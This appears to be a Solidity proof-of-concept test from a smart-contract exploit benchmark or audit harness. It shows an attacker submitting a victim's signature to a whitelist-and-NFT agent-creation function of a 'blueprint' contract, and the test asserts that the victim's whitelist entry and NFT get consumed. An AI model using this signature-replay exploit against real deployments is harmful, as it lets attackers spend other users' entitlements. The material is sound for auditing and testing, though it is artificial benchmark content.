// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_256_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        MockERC721 nft = new MockERC721();
        _setupWhitelist(victim, address(nft), 1);

        bytes32 pid = keccak256("project-replay");
        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, proposal, address(0), url, 1, sig);

        assertEq(uint256(blueprint.whitelistUsers(victim)), 2, "victim whitelist not consumed");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "victim NFT not consumed");
        assertTrue(blueprint.getLatestDeploymentRequestID(victim) != bytes32(0), "no deployment request");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
    }

    function _setupWhitelist(address victim, address nft, uint256 tokenId) private {
        blueprint.setNFTContractAddress(nft);
        blueprint.addWhitelistAddress(victim);
        MockERC721(nft).mint(victim, tokenId);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
